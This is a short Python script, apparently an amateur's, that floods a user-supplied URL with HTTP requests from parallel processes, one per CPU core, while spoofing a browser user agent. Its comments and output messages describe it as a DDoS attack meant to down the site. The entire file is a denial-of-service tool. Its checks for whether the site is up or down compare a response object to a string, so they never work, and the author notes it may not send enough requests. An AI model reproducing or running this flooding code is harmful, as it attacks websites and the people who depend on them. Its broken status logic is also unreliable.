# So a Ddos attack is sending over 500 request or packets per second
# PROBABLY WON'T WORK BECAUSE I'M DUMB
# Yep, can't sumbit enough requests per second with 2 cores, or I'm not sending them right.
# Method: Use multithearding to have multiple requests going at once
# Use urllib.request to spam requests

# http://olympus.realpython.org/profiles/dionysus
from multiprocessing import Process, cpu_count
from urllib.request import Request, urlopen # Lets me send a url request
import mechanicalsoup # To check if the website is still up

user_url = input("Enter a url to request: ") # Input
url = Request(
    url = user_url,
    headers = {'User-Agent': 'Mozilla/5.0'} # Tells the website that it's a user that is using FireFox
)
page_status = mechanicalsoup.Browser().get(user_url)
print(page_status)
if page_status == "<Response [200]>":
    print("Page is up currently")

def request(url):
    while True:
        nothing = urlopen(url)
        nothing, _ = '', nothing

        page_status = mechanicalsoup.Browser().get(user_url)
        if page_status == "<Response [500]>": # Error 500 server side failure
            print("Page successfully downed, or server side requests denied.")
            break


# 2 cores aren't powerful enough
if __name__ == '__main__':
    procs = [] # All running processes
    for i in range(cpu_count()): # Doesn't go over the number of cpus
        proc = Process(target=request, args=(url,))  # instantiating without any argument
        procs.append(proc) # Add it to the processes
        proc.start() # Start the process
    print("Attack started")
    for proc in procs:
        proc.join() # Start everything



print("Attack has be terminated somehow. ")